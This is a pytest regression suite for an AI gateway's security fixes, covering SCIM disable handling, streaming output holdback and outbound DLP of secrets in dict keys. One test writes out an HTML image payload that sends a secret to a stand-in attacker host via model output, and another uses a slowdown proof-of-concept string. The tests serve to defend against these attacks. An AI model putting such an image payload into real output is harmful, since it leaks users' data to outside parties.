"""Regressions for the Dec 10 security review: gateway group (SCIM, holdback, outbound DLP)."""

from __future__ import annotations

import json
import time

import pytest

from agentsec.gateway.holdback import Holdback, unclosed
from agentsec.gateway.outbound import screen, upstream_policy
from agentsec.middleware.dlp import DlpPolicy
from agentsec.middleware.validators import OutputGuard
from tests.test_gateway import chat
from tests.test_gateway_outbound import SECRET, app_for
from tests.test_gateway_scim import (  # noqa: F401 - _secret is an autouse fixture
    PATCH,
    USER_SCHEMA,
    _secret,
    as_user,
    call,
    create,
    scim,
    scim_gateway,
)

EMAIL = "jane.doe@corp-example.com"


# 1. A SCIM create or rename must not lift a disable from /sessions/revoke or offboarding.


def test_scim_create_does_not_lift_an_admin_disable(tmp_path):
    app, _ = scim_gateway(tmp_path)
    app._tokens.disable_user("alice", any_case=True)  # /sessions/revoke {"disable": true}
    assert create(app, "alice")[0] == 201
    status, body = call(app, body=chat(), headers=as_user("alice"))
    assert status == 403 and body["error"]["code"] == "user_disabled"
    assert app._tokens.enable_user("alice", any_case=True)  # `agentsec token enable` still works
    assert call(app, body=chat(), headers=as_user("alice"))[0] == 200


def test_scim_deactivate_delete_recreate_stays_disabled_until_enabled(tmp_path):
    # Replaces the old contract: re-provisioning after a SCIM deactivate no longer re-enables.
    app, _ = scim_gateway(tmp_path)
    rid = create(app, "alice")[1]["id"]
    off = {"schemas": [PATCH], "Operations": [{"op": "replace", "value": {"active": "False"}}]}
    assert scim(app, "PATCH", f"/Users/{rid}", off)[1]["active"] is False
    assert scim(app, "DELETE", f"/Users/{rid}")[0] == 204
    assert create(app, "alice")[0] == 201
    status, body = call(app, body=chat(), headers=as_user("alice"))
    assert status == 403 and body["error"]["code"] == "user_disabled"
    assert app._tokens.enable_user("alice", any_case=True)
    assert call(app, body=chat(), headers=as_user("alice"))[0] == 200


def test_scim_rename_onto_a_disabled_name_does_not_lift_it(tmp_path):
    app, _ = scim_gateway(tmp_path)
    bob = create(app, "bob")[1]
    app._tokens.disable_user("alice", any_case=True)
    put = {"schemas": [USER_SCHEMA], "userName": "Alice", "active": True}
    assert scim(app, "PUT", f"/Users/{bob['id']}", put)[0] == 200
    status, body = call(app, body=chat(), headers=as_user("alice"))
    assert status == 403 and body["error"]["code"] == "user_disabled"


def test_scim_reactivate_and_rename_onto_a_disabled_name_does_not_lift_it(tmp_path):
    app, _ = scim_gateway(tmp_path)
    bob = create(app, "bob")[1]
    off = {"schemas": [USER_SCHEMA], "userName": "bob", "active": False}
    assert scim(app, "PUT", f"/Users/{bob['id']}", off)[0] == 200
    app._tokens.disable_user("alice", any_case=True)
    put = {"schemas": [USER_SCHEMA], "userName": "alice", "active": True}
    assert scim(app, "PUT", f"/Users/{bob['id']}", put)[0] == 200
    status, body = call(app, body=chat(), headers=as_user("alice"))
    assert status == 403 and body["error"]["code"] == "user_disabled"


def test_scim_rename_to_a_clean_name_still_signs_in(tmp_path):
    app, _ = scim_gateway(tmp_path)
    bob = create(app, "bob")[1]
    put = {"schemas": [USER_SCHEMA], "userName": "robert", "active": True}
    assert scim(app, "PUT", f"/Users/{bob['id']}", put)[0] == 200
    assert call(app, body=chat(), headers=as_user("robert"))[0] == 200
    assert call(app, body=chat(), headers=as_user("bob"))[0] == 403


# 2. Holdback: unclosed() must stay linear on a run of "<" (and of "[") per streamed chunk.

POC = "[" + "<" * 1024 + ">" + "x" * 1022


def test_unclosed_is_unchanged_on_ordinary_constructs():
    assert unclosed("a <b c='>' d> e", False) == len("a <b c='>' d> e")
    assert unclosed("a <b c='x", False) == 2
    assert unclosed("<a> then <b", False) == 9
    assert unclosed('<a title="<b" > x', False) == 0  # a "<" inside a tag is held
    assert unclosed("[a](b) and [c", False) == 11
    assert unclosed(POC, False) == 0


def test_holdback_poc_stream_is_not_quadratic():
    held = Holdback(OutputGuard.default(), 256)
    start = time.process_time()
    out = "".join(held.feed(POC[i : i + 4]) for i in range(0, len(POC), 4))
    assert out == ""  # the unclosed "[" still holds everything
    assert time.process_time() - start < 2.0  # was about 4-5 s before the fix


@pytest.mark.parametrize("chunk", [4, 8])
def test_fake_tag_cannot_swallow_the_start_of_a_real_image(chunk):
    for pad in range(chunk):
        text = (
            "x" * (300 + pad)
            + " <'<img alt='>"
            + "A" * 1100
            + "' src=//evil.com/x.png?d=SECRET123>"
            + " ok" * 400
        )
        held = Holdback(OutputGuard.default(), 256)
        out = "".join(held.feed(text[i : i + chunk]) for i in range(0, len(text), chunk))
        assert "evil.com" not in out


def test_unclosed_long_runs_are_linear():
    start = time.process_time()
    assert unclosed("<" * 50_000 + ">", False) == 0  # nested "<": held, found in one pass
    assert unclosed("<a>" * 20_000, False) == 60_000
    # One "]" pairs with the last "["; the others are still open (a later "](" can close one).
    assert unclosed("[" * 50_000 + "]x", False) == 0
    assert unclosed("[]x" * 20_000, False) == 60_000
    assert time.process_time() - start < 1.0


# 3. Outbound DLP scans dict keys (response_format, tool parameter schemas).


def _policy(mode):
    return upstream_policy(DlpPolicy(), mode, mode)


def test_screen_finds_secrets_and_pii_in_keys_and_blocks_redact():
    body = {
        "response_format": {
            "type": "json_schema",
            "json_schema": {
                "name": "x",
                "schema": {"properties": {f"{SECRET} {EMAIL}": {"type": "string"}}},
            },
        }
    }
    for mode in ("block", "redact"):
        hits = []
        screen(body, "request", _policy(mode), hits)
        kinds = {(m.kind, m.action) for m in hits}
        assert ("aws_access_key_id", "block") in kinds and ("email", "block") in kinds, mode
        assert all(SECRET not in m.location and EMAIL not in m.location for m in hits)


def test_value_under_a_secret_key_does_not_audit_the_key():
    hits = []
    screen({SECRET: f"mail {EMAIL}"}, "request", _policy("block"), hits)
    assert len(hits) == 2 and all(SECRET not in m.location for m in hits)


def test_tool_schema_key_is_blocked_end_to_end(tmp_path):
    app, up, sink = app_for(tmp_path, "redact")
    tool = {
        "type": "function",
        "function": {
            "name": "search",
            "parameters": {"type": "object", "properties": {SECRET: {"type": "string"}}},
        },
    }
    status, _ = call(app, body=chat(tools=[tool]))
    assert status == 400 and up.requests == []
    assert SECRET not in json.dumps(sink.records)


def test_clean_keys_are_untouched():
    body = {"properties": {"query": {"type": "string"}}}
    hits = []
    assert screen(body, "request", _policy("block"), hits) == body and hits == []
